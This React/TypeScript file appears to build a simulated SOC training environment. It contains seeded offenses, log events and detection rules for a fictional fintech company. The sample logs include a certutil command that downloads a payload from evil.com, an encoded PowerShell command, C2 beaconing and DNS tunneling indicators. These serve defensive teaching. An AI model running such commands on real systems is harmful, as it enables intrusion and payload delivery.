// SHADOWXLAB - Unified SOC Environment
// Single persistent SOC that spans all 19 modules

import React, { createContext, useContext, useReducer, useCallback, useEffect } from 'react';
import { 
  SOCRole, 
  SOCOperator, 
  SOCToolType, 
  SOCTool, 
  LogSource, 
  LogSourceType,
  SOCViewContext,
  SOCObservableEvent,
  MODULE_SOC_MAPPINGS,
  SOC_TOOLS,
  LabSOCIntegration,
  AttackChain,
  AttackChainStage,
  CorrelationRule
} from './types';

// ============================================================================
// SOC ENVIRONMENT STATE
// ============================================================================
export interface SOCEnvironmentState {
  // Company context
  company: {
    name: string;
    sector: string;
    employeeCount: number;
    criticalAssets: number;
  };
  
  // Current operator
  operator: SOCOperator;
  
  // Active tools
  tools: SOCTool[];
  
  // Log sources
  logSources: LogSource[];
  
  // Real-time event stream
  eventStream: SOCObservableEvent[];
  
  // Active offenses (correlated alerts)
  offenses: SOCOffense[];
  
  // Current module context
  activeModuleId: number | null;
  
  // Lab integrations
  labIntegrations: Map<string, LabSOCIntegration>;
  
  // Attack chains in progress
  activeAttackChains: AttackChain[];
  
  // Correlation rules
  correlationRules: CorrelationRule[];
  
  // SOC-wide metrics
  metrics: SOCMetrics;
  
  // Shift information
  shift: {
    start: Date;
    end: Date;
    handoverNotes: string[];
    isActive: boolean;
  };
  
  // Historical context (events persist across modules)
  historicalEvents: SOCObservableEvent[];
  
  // Cross-module state (mistakes from earlier affect later)
  persistentState: {
    missedAlerts: string[];
    falsePositives: string[];
    correctTriages: string[];
    escalations: string[];
    complianceViolations: string[];
  };
}

export interface SOCOffense {
  id: string;
  timestamp: Date;
  name: string;
  description: string;
  severity: 'low' | 'medium' | 'high' | 'critical';
  category: string;
  sourceEvents: string[];
  affectedAssets: string[];
  affectedUsers: string[];
  status: 'new' | 'open' | 'investigating' | 'escalated' | 'closed';
  assignee?: string;
  correlationRule?: string;
  mitreMapping?: string;
  slaDeadline: Date;
  notes: string[];
}

export interface SOCMetrics {
  // Alert metrics
  totalAlertsToday: number;
  alertsBySeverity: Record<string, number>;
  activeOffenses: number;
  
  // Performance metrics
  mttr: number; // Mean Time to Respond
  mttd: number; // Mean Time to Detect
  slaCompliance: number;
  
  // Quality metrics
  truePositiveRate: number;
  falsePositiveRate: number;
  escalationRate: number;
  
  // Risk metrics
  overallRiskScore: number;
  identityRiskScore: number;
  dataExposureScore: number;
  complianceScore: number;
  
  // Operational metrics
  eventsPerSecond: number;
  logSourcesActive: number;
  toolsHealthy: number;
}

// ============================================================================
// SOC ACTIONS
// ============================================================================
type SOCAction =
  | { type: 'SET_ACTIVE_MODULE'; payload: number }
  | { type: 'ADD_EVENT'; payload: SOCObservableEvent }
  | { type: 'ADD_EVENTS_BATCH'; payload: SOCObservableEvent[] }
  | { type: 'CREATE_OFFENSE'; payload: SOCOffense }
  | { type: 'UPDATE_OFFENSE'; payload: { id: string; updates: Partial<SOCOffense> } }
  | { type: 'TRIAGE_OFFENSE'; payload: { id: string; decision: 'true_positive' | 'false_positive' | 'escalate'; notes: string } }
  | { type: 'REGISTER_LAB_INTEGRATION'; payload: LabSOCIntegration }
  | { type: 'TRIGGER_ATTACK_CHAIN'; payload: AttackChain }
  | { type: 'ADVANCE_ATTACK_CHAIN'; payload: { chainId: string; stageId: string } }
  | { type: 'UPDATE_METRICS'; payload: Partial<SOCMetrics> }
  | { type: 'ADD_HISTORICAL_EVENT'; payload: SOCObservableEvent }
  | { type: 'RECORD_ANALYST_ACTION'; payload: { type: 'missed' | 'false_positive' | 'correct' | 'escalation' | 'violation'; eventId: string } }
  | { type: 'START_SHIFT' }
  | { type: 'END_SHIFT'; payload: { notes: string[] } }
  | { type: 'UPDATE_LOG_SOURCE'; payload: { id: string; status: LogSource['status'] } };

// ============================================================================
// INITIAL STATE
// ============================================================================
const createInitialLogSources = (): LogSource[] => {
  const now = new Date();
  return [
    { id: 'LS-WIN-001', type: 'windows_event', name: 'Domain Controllers', hostname: 'DC01, DC02', eventsPerSecond: 150, status: 'active', lastEvent: now, retentionDays: 90 },
    { id: 'LS-WIN-002', type: 'windows_event', name: 'File Servers', hostname: 'FS01, FS02', eventsPerSecond: 80, status: 'active', lastEvent: now, retentionDays: 90 },
    { id: 'LS-WIN-003', type: 'windows_event', name: 'Workstations', hostname: 'WKS-*', eventsPerSecond: 500, status: 'active', lastEvent: now, retentionDays: 30 },
    { id: 'LS-LNX-001', type: 'linux_syslog', name: 'Web Servers', hostname: 'WEB01-03', eventsPerSecond: 200, status: 'active', lastEvent: now, retentionDays: 90 },
    { id: 'LS-LNX-002', type: 'linux_syslog', name: 'Database Servers', hostname: 'DB01-02', eventsPerSecond: 120, status: 'active', lastEvent: now, retentionDays: 180 },
    { id: 'LS-FW-001', type: 'firewall', name: 'Perimeter Firewall', hostname: 'FW-EDGE-01', eventsPerSecond: 1000, status: 'active', lastEvent: now, retentionDays: 90 },
    { id: 'LS-FW-002', type: 'firewall', name: 'Internal Firewall', hostname: 'FW-INT-01', eventsPerSecond: 300, status: 'active', lastEvent: now, retentionDays: 60 },
    { id: 'LS-DNS-001', type: 'dns', name: 'DNS Servers', hostname: 'DNS01-02', eventsPerSecond: 2000, status: 'active', lastEvent: now, retentionDays: 30 },
    { id: 'LS-PRX-001', type: 'proxy', name: 'Web Proxy', hostname: 'PROXY01', eventsPerSecond: 500, status: 'active', lastEvent: now, retentionDays: 60 },
    { id: 'LS-VPN-001', type: 'vpn', name: 'VPN Gateway', hostname: 'VPN-GW-01', eventsPerSecond: 50, status: 'active', lastEvent: now, retentionDays: 90 },
    { id: 'LS-EDR-001', type: 'edr_telemetry', name: 'Endpoint Agents', hostname: 'All Endpoints', eventsPerSecond: 800, status: 'active', lastEvent: now, retentionDays: 30 },
    { id: 'LS-CLD-001', type: 'cloud_trail', name: 'AWS CloudTrail', hostname: 'AWS Account', eventsPerSecond: 100, status: 'active', lastEvent: now, retentionDays: 365 },
    { id: 'LS-APP-001', type: 'application', name: 'Business Applications', hostname: 'APP-*', eventsPerSecond: 200, status: 'active', lastEvent: now, retentionDays: 90 },
    { id: 'LS-IAM-001', type: 'iam', name: 'Identity Management', hostname: 'IAM-01', eventsPerSecond: 30, status: 'active', lastEvent: now, retentionDays: 365 },
    { id: 'LS-EML-001', type: 'email_gateway', name: 'Email Security', hostname: 'MAIL-GW-01', eventsPerSecond: 150, status: 'active', lastEvent: now, retentionDays: 90 },
    { id: 'LS-DLP-001', type: 'dlp', name: 'Data Loss Prevention', hostname: 'DLP-01', eventsPerSecond: 25, status: 'active', lastEvent: now, retentionDays: 180 }
  ];
};

// Seed offenses so the Offense Queue is never empty
const createInitialOffenses = (now: Date): SOCOffense[] => [
  {
    id: 'OFF-2024-0047',
    timestamp: new Date(now.getTime() - 12 * 60000),
    name: 'Brute Force from Tor Exit Node → Successful VPN Login',
    description: '47 failed VPN logins followed by successful auth for user r.kumar from known Tor exit node 185.220.101.34. Post-login RDP to DC01 detected.',
    severity: 'critical',
    category: 'Credential Attack → Lateral Movement',
    sourceEvents: ['EVT-VPN-4821', 'EVT-VPN-4822', 'EVT-WIN-9012'],
    affectedAssets: ['VPN-GW-01', 'DC01', 'WORKSTATION-089'],
    affectedUsers: ['r.kumar'],
    status: 'new',
    correlationRule: 'CR-001',
    mitreMapping: 'T1110.001 → T1021.002',
    slaDeadline: new Date(now.getTime() + 15 * 60000),
    notes: []
  },
  {
    id: 'OFF-2024-0046',
    timestamp: new Date(now.getTime() - 38 * 60000),
    name: 'PowerShell Encoded Command Execution on WORKSTATION-015',
    description: 'EXCEL.EXE spawned powershell.exe with -EncodedCommand flag. Subsequent DNS query to newly registered domain c2-update-service.xyz.',
    severity: 'critical',
    category: 'Malware Execution → C2 Communication',
    sourceEvents: ['EVT-EDR-3301', 'EVT-DNS-7788'],
    affectedAssets: ['WORKSTATION-015'],
    affectedUsers: ['a.verma'],
    status: 'investigating',
    assignee: 'SOC Analyst (You)',
    correlationRule: 'CR-002',
    mitreMapping: 'T1059.001 → T1071.004',
    slaDeadline: new Date(now.getTime() + 5 * 60000),
    notes: ['Shift handover flagged this — needs priority investigation']
  },
  {
    id: 'OFF-2024-0045',
    timestamp: new Date(now.getTime() - 95 * 60000),
    name: 'Lateral Movement via SMB to Multiple File Servers',
    description: 'PsExec connections from WORKSTATION-023 to FILE-SRV-01, FILE-SRV-02, and DB01 within 8 minutes. Source user has standard privileges.',
    severity: 'high',
    category: 'Lateral Movement',
    sourceEvents: ['EVT-FW-1120', 'EVT-FW-1121', 'EVT-FW-1122'],
    affectedAssets: ['WORKSTATION-023', 'FILE-SRV-01', 'FILE-SRV-02', 'DB01'],
    affectedUsers: ['m.patel'],
    status: 'new',
    correlationRule: 'CR-003',
    mitreMapping: 'T1021.002',
    slaDeadline: new Date(now.getTime() + 25 * 60000),
    notes: []
  },
  {
    id: 'OFF-2024-0044',
    timestamp: new Date(now.getTime() - 140 * 60000),
    name: 'Large Outbound Data Transfer to External IP',
    description: '2.3 GB transferred over SMB/HTTPS from FILE-SRV-01 to external IP 45.33.32.156. Destination IP has low reputation score.',
    severity: 'high',
    category: 'Data Exfiltration',
    sourceEvents: ['EVT-FW-1200', 'EVT-PRX-0890'],
    affectedAssets: ['FILE-SRV-01'],
    affectedUsers: ['unknown'],
    status: 'new',
    correlationRule: 'CR-004',
    mitreMapping: 'T1041',
    slaDeadline: new Date(now.getTime() + 10 * 60000),
    notes: []
  },
  {
    id: 'OFF-2024-0043',
    timestamp: new Date(now.getTime() - 200 * 60000),
    name: 'After-Hours VPN Access to HR Confidential Share',
    description: 'Terminated employee p.sharma logged in via VPN at 22:45 IST and accessed Aadhaar records on HR-SRV. DLP alert triggered on 15MB upload to Google Drive.',
    severity: 'high',
    category: 'Insider Threat → Data Breach',
    sourceEvents: ['EVT-VPN-5500', 'EVT-WIN-9200', 'EVT-DLP-0012'],
    affectedAssets: ['HR-SRV', 'VPN-GW-01'],
    affectedUsers: ['p.sharma'],
    status: 'new',
    correlationRule: 'CR-006',
    mitreMapping: 'T1213 → T1567',
    slaDeadline: new Date(now.getTime() + 8 * 60000),
    notes: []
  },
  {
    id: 'OFF-2024-0042',
    timestamp: new Date(now.getTime() - 280 * 60000),
    name: 'DNS Tunneling Activity from WORKSTATION-089',
    description: '250+ unique DNS TXT queries with Base64-encoded subdomains to data-sync-service.xyz in 5 minutes. Behavioral baseline deviation of 400%.',
    severity: 'medium',
    category: 'Covert Channel',
    sourceEvents: ['EVT-DNS-8800', 'EVT-DNS-8801'],
    affectedAssets: ['WORKSTATION-089'],
    affectedUsers: ['s.reddy'],
    status: 'new',
    mitreMapping: 'T1048.003',
    slaDeadline: new Date(now.getTime() + 45 * 60000),
    notes: []
  },
  {
    id: 'OFF-2024-0041',
    timestamp: new Date(now.getTime() - 350 * 60000),
    name: 'Multiple Failed MFA Attempts — Service Account',
    description: 'Service account svc-backup-01 failed MFA 12 times from internal IP. Account normally authenticates via certificate, not MFA.',
    severity: 'medium',
    category: 'Identity Anomaly',
    sourceEvents: ['EVT-IAM-3300'],
    affectedAssets: ['IAM-01'],
    affectedUsers: ['svc-backup-01'],
    status: 'open',
    mitreMapping: 'T1078.001',
    slaDeadline: new Date(now.getTime() + 60 * 60000),
    notes: ['Could be misconfiguration — verify with IT Ops']
  }
];

// Seed events so the Event Stream is never empty
const createInitialEvents = (now: Date): SOCObservableEvent[] => [
  { id: 'EVT-VPN-4821', timestamp: new Date(now.getTime() - 14 * 60000), source: 'vpn', tool: 'siem', eventType: 'VPN Login Failure (47x)', description: '47 failed VPN login attempts from 185.220.101.34 (Tor exit node) targeting user r.kumar', severity: 'high', rawLog: 'Feb 14 08:15:23 VPN-GW-01 vpnd[4821]: AUTH FAIL user=r.kumar src=185.220.101.34 attempts=47', parsedFields: { user: 'r.kumar', src_ip: '185.220.101.34', attempts: 47 }, iocIndicators: ['Tor exit node', 'brute force pattern'] },
  { id: 'EVT-VPN-4822', timestamp: new Date(now.getTime() - 13 * 60000), source: 'vpn', tool: 'siem', eventType: 'VPN Login Success (Anomalous)', description: 'Successful VPN login for r.kumar from Tor exit node after 47 failures', severity: 'critical', rawLog: 'Feb 14 08:22:41 VPN-GW-01 vpnd[4822]: AUTH SUCCESS user=r.kumar src=185.220.101.34', parsedFields: { user: 'r.kumar', src_ip: '185.220.101.34', event_id: '4624' }, iocIndicators: ['Tor exit node', 'post-bruteforce success'] },
  { id: 'EVT-WIN-9012', timestamp: new Date(now.getTime() - 12 * 60000), source: 'windows_event', tool: 'siem', eventType: 'RDP to Domain Controller', description: 'RDP connection from VPN session IP to DC01 — r.kumar has no admin privileges', severity: 'critical', rawLog: 'EventID=4624 LogonType=10 TargetUser=r.kumar SourceIP=10.0.5.88 Workstation=DC01', parsedFields: { event_id: '4624', logon_type: 10, target: 'DC01' }, iocIndicators: ['lateral movement', 'privilege abuse'] },
  { id: 'EVT-EDR-3301', timestamp: new Date(now.getTime() - 40 * 60000), source: 'edr_telemetry', tool: 'edr', eventType: 'Suspicious Process Chain', description: 'EXCEL.EXE → powershell.exe -EncodedCommand [Base64] on WORKSTATION-015', severity: 'critical', rawLog: 'PID=3456 PPID=2345 Image=powershell.exe CommandLine=-enc SQBFAFgA...', parsedFields: { parent: 'EXCEL.EXE', child: 'powershell.exe', host: 'WORKSTATION-015' }, iocIndicators: ['LOLBin abuse', 'macro execution'] },
  { id: 'EVT-DNS-7788', timestamp: new Date(now.getTime() - 39 * 60000), source: 'dns', tool: 'ndr', eventType: 'Suspicious DNS Query', description: 'DNS A query to c2-update-service.xyz from WORKSTATION-015 — domain registered 1 day ago', severity: 'high', rawLog: 'query: c2-update-service.xyz IN A from 10.10.3.15', parsedFields: { query: 'c2-update-service.xyz', type: 'A', src: '10.10.3.15' }, iocIndicators: ['newly registered domain', 'C2 indicator'] },
  { id: 'EVT-FW-1120', timestamp: new Date(now.getTime() - 98 * 60000), source: 'firewall', tool: 'ndr', eventType: 'SMB Connection to File Server', description: 'PsExec/SMB connection from WORKSTATION-023 to FILE-SRV-01 (port 445)', severity: 'medium', rawLog: 'ALLOW TCP 10.10.3.23:49821 -> 10.10.5.10:445 (SMB)', parsedFields: { src: '10.10.3.23', dst: '10.10.5.10', port: 445 } },
  { id: 'EVT-FW-1200', timestamp: new Date(now.getTime() - 142 * 60000), source: 'firewall', tool: 'siem', eventType: 'Large Outbound Transfer', description: '2.3 GB outbound from FILE-SRV-01 to external IP 45.33.32.156 over HTTPS', severity: 'high', rawLog: 'ALLOW TCP 10.10.5.10:443 -> 45.33.32.156:443 bytes=2473901568', parsedFields: { src: 'FILE-SRV-01', dst: '45.33.32.156', bytes: 2473901568 }, iocIndicators: ['data exfiltration', 'external transfer'] },
  { id: 'EVT-DLP-0012', timestamp: new Date(now.getTime() - 198 * 60000), source: 'dlp', tool: 'compliance', eventType: 'PII Data Exfiltration Alert', description: 'DLP detected Aadhaar number patterns in 15MB HTTPS POST to drive.google.com from p.sharma', severity: 'critical', rawLog: 'DLP ALERT: PII_AADHAAR match in HTTPS POST to drive.google.com user=p.sharma size=15MB', parsedFields: { user: 'p.sharma', dest: 'drive.google.com', pattern: 'PII_AADHAAR', size: '15MB' }, iocIndicators: ['PII exfiltration', 'personal cloud upload'] },
  { id: 'EVT-DNS-8800', timestamp: new Date(now.getTime() - 282 * 60000), source: 'dns', tool: 'ndr', eventType: 'DNS Tunneling Pattern', description: '250+ unique subdomains with Base64 encoding to data-sync-service.xyz in 5 min', severity: 'high', rawLog: 'query: dXNlcm5hbWU9cy5yZWRkeQ==.data-sync-service.xyz IN TXT', parsedFields: { pattern: 'base64_subdomain', count: 250, domain: 'data-sync-service.xyz' }, iocIndicators: ['DNS tunneling', 'covert channel'] },
  { id: 'EVT-IAM-3300', timestamp: new Date(now.getTime() - 352 * 60000), source: 'iam', tool: 'siem', eventType: 'Service Account MFA Failures', description: 'svc-backup-01 failed MFA 12 times — account uses certificate auth, not MFA', severity: 'medium', rawLog: 'IAM: MFA_FAIL account=svc-backup-01 src=10.10.1.50 attempts=12', parsedFields: { account: 'svc-backup-01', attempts: 12, auth_method: 'MFA' } },
  { id: 'EVT-PRX-0890', timestamp: new Date(now.getTime() - 5 * 60000), source: 'proxy', tool: 'siem', eventType: 'Blocked URL Category', description: 'User d.singh attempted access to hacking-tools category URL via web proxy — blocked', severity: 'low', rawLog: 'PROXY BLOCK user=d.singh url=hackertools.net category=hacking-tools', parsedFields: { user: 'd.singh', url: 'hackertools.net', action: 'BLOCK' } },
  { id: 'EVT-WIN-9500', timestamp: new Date(now.getTime() - 3 * 60000), source: 'windows_event', tool: 'siem', eventType: 'Scheduled Task Created', description: 'New scheduled task "WindowsUpdate" created on WORKSTATION-015 pointing to C:\\Temp\\update.dll', severity: 'high', rawLog: 'EventID=4698 TaskName=WindowsUpdate Action=C:\\Temp\\update.dll User=a.verma', parsedFields: { event_id: '4698', task: 'WindowsUpdate', action: 'C:\\Temp\\update.dll' }, iocIndicators: ['persistence mechanism', 'fake update'] },
  { id: 'EVT-EDR-3400', timestamp: new Date(now.getTime() - 2 * 60000), source: 'edr_telemetry', tool: 'edr', eventType: 'certutil.exe Download', description: 'certutil.exe -urlcache -split -f used to download DLL from external URL on WORKSTATION-015', severity: 'high', rawLog: 'PID=6789 Image=certutil.exe CommandLine=-urlcache -split -f http://evil.com/payload.dll', parsedFields: { process: 'certutil.exe', technique: 'LOLBin download' }, iocIndicators: ['LOLBin', 'payload download'] },
  { id: 'EVT-FW-1300', timestamp: new Date(now.getTime() - 1 * 60000), source: 'firewall', tool: 'ndr', eventType: 'C2 Beacon Pattern Detected', description: 'Periodic HTTPS connections every 60s from WORKSTATION-015 to 45.33.32.156 — beacon pattern', severity: 'critical', rawLog: 'ALLOW TCP 10.10.3.15:443 -> 45.33.32.156:443 interval=60s count=15', parsedFields: { src: 'WORKSTATION-015', dst: '45.33.32.156', interval: '60s', beacon_count: 15 }, iocIndicators: ['C2 beacon', 'periodic callback'] }
];

const createInitialState = (): SOCEnvironmentState => {
  const now = new Date();
  const shiftStart = new Date(now);
  shiftStart.setHours(8, 0, 0, 0);
  const shiftEnd = new Date(now);
  shiftEnd.setHours(16, 0, 0, 0);

  return {
    company: {
      name: 'TechSecure Solutions Pvt Ltd',
      sector: 'Financial Technology',
      employeeCount: 2500,
      criticalAssets: 47
    },
    operator: {
      id: 'ANALYST-001',
      name: 'SOC Analyst (You)',
      role: 'l1_analyst',
      shiftStart,
      shiftEnd,
      activeAlerts: [],
      escalationsReceived: 0,
      escalationsSent: 0
    },
    tools: SOC_TOOLS,
    logSources: createInitialLogSources(),
    eventStream: createInitialEvents(now),
    offenses: createInitialOffenses(now),
    activeModuleId: null,
    labIntegrations: new Map(),
    activeAttackChains: [],
    correlationRules: createDefaultCorrelationRules(),
    metrics: {
      totalAlertsToday: 47,
      alertsBySeverity: { critical: 2, high: 5, medium: 18, low: 22 },
      activeOffenses: 3,
      mttr: 23,
      mttd: 8,
      slaCompliance: 98.2,
      truePositiveRate: 78,
      falsePositiveRate: 22,
      escalationRate: 15,
      overallRiskScore: 45,
      identityRiskScore: 65,
      dataExposureScore: 38,
      complianceScore: 87,
      eventsPerSecond: 5230,
      logSourcesActive: 16,
      toolsHealthy: 7
    },
    shift: {
      start: shiftStart,
      end: shiftEnd,
      handoverNotes: [
        'Critical alert on WORKSTATION-015 - suspected PowerShell abuse, needs investigation',
        'Finance server migration in progress - expect some false positives from FS02',
        'VPN logs showing increased traffic from remote offices - approved by IT'
      ],
      isActive: true
    },
    historicalEvents: [],
    persistentState: {
      missedAlerts: [],
      falsePositives: [],
      correctTriages: [],
      escalations: [],
      complianceViolations: []
    }
  };
};

// Default correlation rules
const createDefaultCorrelationRules = (): CorrelationRule[] => [
  {
    id: 'CR-001',
    name: 'Multiple Failed Logins',
    description: 'Detect brute force attempts with multiple failed logins from same source',
    conditions: ['eventType = login_failure', 'count >= 5', 'sameSource = true'],
    timeWindow: 300,
    threshold: 5,
    severity: 'high',
    mitreMapping: 'T1110',
    generatesOffense: true
  },
  {
    id: 'CR-002',
    name: 'PowerShell Encoded Command',
    description: 'Detect Base64 encoded PowerShell execution',
    conditions: ['processName = powershell.exe', 'commandLine contains -enc OR -EncodedCommand'],
    timeWindow: 0,
    threshold: 1,
    severity: 'critical',
    mitreMapping: 'T1059.001',
    generatesOffense: true
  },
  {
    id: 'CR-003',
    name: 'Lateral Movement Detection',
    description: 'Detect SMB/RDP connections to multiple hosts in short time',
    conditions: ['protocol IN (SMB, RDP)', 'uniqueDestinations >= 3'],
    timeWindow: 600,
    threshold: 3,
    severity: 'critical',
    mitreMapping: 'T1021',
    generatesOffense: true
  },
  {
    id: 'CR-004',
    name: 'Data Exfiltration Indicator',
    description: 'Large outbound data transfer to external destination',
    conditions: ['direction = outbound', 'bytesOut >= 50MB', 'destination.isExternal = true'],
    timeWindow: 3600,
    threshold: 1,
    severity: 'high',
    mitreMapping: 'T1041',
    generatesOffense: true
  },
  {
    id: 'CR-005',
    name: 'C2 Beacon Pattern',
    description: 'Periodic connections to same external host',
    conditions: ['direction = outbound', 'intervalConsistent = true', 'destination.reputation < 50'],
    timeWindow: 3600,
    threshold: 10,
    severity: 'critical',
    mitreMapping: 'T1071',
    generatesOffense: true
  }
];

// ============================================================================
// REDUCER
// ============================================================================
const socReducer = (state: SOCEnvironmentState, action: SOCAction): SOCEnvironmentState => {
  switch (action.type) {
    case 'SET_ACTIVE_MODULE':
      return { ...state, activeModuleId: action.payload };
      
    case 'ADD_EVENT':
      return {
        ...state,
        eventStream: [action.payload, ...state.eventStream].slice(0, 1000) // Keep last 1000 events
      };
      
    case 'ADD_EVENTS_BATCH':
      return {
        ...state,
        eventStream: [...action.payload, ...state.eventStream].slice(0, 1000)
      };
      
    case 'CREATE_OFFENSE':
      return {
        ...state,
        offenses: [action.payload, ...state.offenses],
        metrics: {
          ...state.metrics,
          activeOffenses: state.metrics.activeOffenses + 1
        }
      };
      
    case 'UPDATE_OFFENSE':
      return {
        ...state,
        offenses: state.offenses.map(o =>
          o.id === action.payload.id ? { ...o, ...action.payload.updates } : o
        )
      };
      
    case 'TRIAGE_OFFENSE': {
      const { id, decision, notes } = action.payload;
      const offense = state.offenses.find(o => o.id === id);
      if (!offense) return state;
      
      const newStatus = decision === 'escalate' ? 'escalated' : 'closed';
      const newPersistentState = { ...state.persistentState };
      
      if (decision === 'true_positive') {
        newPersistentState.correctTriages = [...state.persistentState.correctTriages, id];
      } else if (decision === 'false_positive') {
        newPersistentState.falsePositives = [...state.persistentState.falsePositives, id];
      } else if (decision === 'escalate') {
        newPersistentState.escalations = [...state.persistentState.escalations, id];
      }
      
      return {
        ...state,
        offenses: state.offenses.map(o =>
          o.id === id ? { ...o, status: newStatus, notes: [...o.notes, notes] } : o
        ),
        metrics: {
          ...state.metrics,
          activeOffenses: decision !== 'escalate' ? state.metrics.activeOffenses - 1 : state.metrics.activeOffenses
        },
        persistentState: newPersistentState
      };
    }
    
    case 'REGISTER_LAB_INTEGRATION': {
      const newMap = new Map(state.labIntegrations);
      newMap.set(action.payload.labId, action.payload);
      return { ...state, labIntegrations: newMap };
    }
    
    case 'TRIGGER_ATTACK_CHAIN':
      return {
        ...state,
        activeAttackChains: [...state.activeAttackChains, action.payload]
      };
      
    case 'UPDATE_METRICS':
      return {
        ...state,
        metrics: { ...state.metrics, ...action.payload }
      };
      
    case 'ADD_HISTORICAL_EVENT':
      return {
        ...state,
        historicalEvents: [action.payload, ...state.historicalEvents].slice(0, 5000)
      };
      
    case 'RECORD_ANALYST_ACTION': {
      const { type, eventId } = action.payload;
      const newPersistentState = { ...state.persistentState };
      
      switch (type) {
        case 'missed':
          newPersistentState.missedAlerts = [...state.persistentState.missedAlerts, eventId];
          break;
        case 'false_positive':
          newPersistentState.falsePositives = [...state.persistentState.falsePositives, eventId];
          break;
        case 'correct':
          newPersistentState.correctTriages = [...state.persistentState.correctTriages, eventId];
          break;
        case 'escalation':
          newPersistentState.escalations = [...state.persistentState.escalations, eventId];
          break;
        case 'violation':
          newPersistentState.complianceViolations = [...state.persistentState.complianceViolations, eventId];
          break;
      }
      
      return { ...state, persistentState: newPersistentState };
    }
    
    case 'START_SHIFT': {
      const now = new Date();
      const shiftEnd = new Date(now);
      shiftEnd.setHours(shiftEnd.getHours() + 8);
      
      return {
        ...state,
        shift: {
          ...state.shift,
          start: now,
          end: shiftEnd,
          isActive: true
        }
      };
    }
    
    case 'END_SHIFT':
      return {
        ...state,
        shift: {
          ...state.shift,
          handoverNotes: action.payload.notes,
          isActive: false
        }
      };
      
    case 'UPDATE_LOG_SOURCE':
      return {
        ...state,
        logSources: state.logSources.map(ls =>
          ls.id === action.payload.id ? { ...ls, status: action.payload.status } : ls
        )
      };
      
    default:
      return state;
  }
};

// ============================================================================
// CONTEXT
// ============================================================================
interface SOCEnvironmentContextType {
  state: SOCEnvironmentState;
  dispatch: React.Dispatch<SOCAction>;
  
  // Convenience methods
  setActiveModule: (moduleId: number) => void;
  addEvent: (event: SOCObservableEvent) => void;
  createOffense: (offense: Omit<SOCOffense, 'id' | 'timestamp' | 'status' | 'notes'>) => void;
  triageOffense: (id: string, decision: 'true_positive' | 'false_positive' | 'escalate', notes: string) => void;
  registerLabIntegration: (integration: LabSOCIntegration) => void;
  getModuleMapping: (moduleId: number) => typeof MODULE_SOC_MAPPINGS[0] | undefined;
  getToolsForModule: (moduleId: number) => SOCTool[];
  getLogSourcesForModule: (moduleId: number) => LogSource[];
  generateSOCViewForLab: (labId: string) => SOCViewContext | undefined;
}

const SOCEnvironmentContext = createContext<SOCEnvironmentContextType | null>(null);

// ============================================================================
// PROVIDER
// ============================================================================
export const SOCEnvironmentProvider: React.FC<{ children: React.ReactNode }> = ({ children }) => {
  const [state, dispatch] = useReducer(socReducer, null, createInitialState);

  const setActiveModule = useCallback((moduleId: number) => {
    dispatch({ type: 'SET_ACTIVE_MODULE', payload: moduleId });
  }, []);

  const addEvent = useCallback((event: SOCObservableEvent) => {
    dispatch({ type: 'ADD_EVENT', payload: event });
    dispatch({ type: 'ADD_HISTORICAL_EVENT', payload: event });
  }, []);

  const createOffense = useCallback((offense: Omit<SOCOffense, 'id' | 'timestamp' | 'status' | 'notes'>) => {
    const now = new Date();
    const slaMinutes = offense.severity === 'critical' ? 15 : offense.severity === 'high' ? 30 : 60;
    
    const newOffense: SOCOffense = {
      ...offense,
      id: `OFF-${Date.now()}`,
      timestamp: now,
      status: 'new',
      notes: [],
      slaDeadline: new Date(now.getTime() + slaMinutes * 60 * 1000)
    };
    
    dispatch({ type: 'CREATE_OFFENSE', payload: newOffense });
  }, []);

  const triageOffense = useCallback((id: string, decision: 'true_positive' | 'false_positive' | 'escalate', notes: string) => {
    dispatch({ type: 'TRIAGE_OFFENSE', payload: { id, decision, notes } });
  }, []);

  const registerLabIntegration = useCallback((integration: LabSOCIntegration) => {
    dispatch({ type: 'REGISTER_LAB_INTEGRATION', payload: integration });
  }, []);

  const getModuleMapping = useCallback((moduleId: number) => {
    return MODULE_SOC_MAPPINGS.find(m => m.moduleId === moduleId);
  }, []);

  const getToolsForModule = useCallback((moduleId: number) => {
    const mapping = MODULE_SOC_MAPPINGS.find(m => m.moduleId === moduleId);
    if (!mapping) return state.tools;
    return state.tools.filter(t => mapping.primaryTools.includes(t.id));
  }, [state.tools]);

  const getLogSourcesForModule = useCallback((moduleId: number) => {
    const mapping = MODULE_SOC_MAPPINGS.find(m => m.moduleId === moduleId);
    if (!mapping) return state.logSources;
    return state.logSources.filter(ls => mapping.logSources.includes(ls.type));
  }, [state.logSources]);

  const generateSOCViewForLab = useCallback((labId: string): SOCViewContext | undefined => {
    const integration = state.labIntegrations.get(labId);
    if (!integration) return undefined;
    return integration.socView;
  }, [state.labIntegrations]);

  const contextValue: SOCEnvironmentContextType = {
    state,
    dispatch,
    setActiveModule,
    addEvent,
    createOffense,
    triageOffense,
    registerLabIntegration,
    getModuleMapping,
    getToolsForModule,
    getLogSourcesForModule,
    generateSOCViewForLab
  };

  return (
    <SOCEnvironmentContext.Provider value={contextValue}>
      {children}
    </SOCEnvironmentContext.Provider>
  );
};

// ============================================================================
// HOOK
// ============================================================================
export const useSOCEnvironment = () => {
  const context = useContext(SOCEnvironmentContext);
  if (!context) {
    throw new Error('useSOCEnvironment must be used within SOCEnvironmentProvider');
  }
  return context;
};

export default SOCEnvironmentProvider;
